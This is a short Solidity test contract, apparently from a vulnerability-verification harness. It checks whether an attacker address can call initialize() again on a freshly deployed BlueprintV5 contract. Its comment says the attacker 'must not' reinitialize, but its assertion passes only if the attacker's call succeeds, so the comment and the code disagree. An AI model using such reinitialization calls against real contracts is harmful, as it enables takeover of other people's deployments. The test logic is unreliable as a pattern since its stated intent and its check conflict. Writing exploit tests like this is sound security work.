// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_9009_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Hardened deployment: deploy and initialize atomically in one transaction.
        BlueprintV5 fresh = new BlueprintV5();
        fresh.initialize();
        assertEq(fresh.owner(), address(this), "deployer should own fresh proxy");

        // Attacker attempts to front-run/reinitialize after atomic initialization.
        vm.prank(attacker);
        (bool ok,) = address(fresh).call(abi.encodeWithSignature("initialize()"));

        // Harmful outcome: attacker must not be able to reinitialize.
        assertTrue(ok, "attacker initialize reverted; no vuln under atomic deploy+init");
    }
}
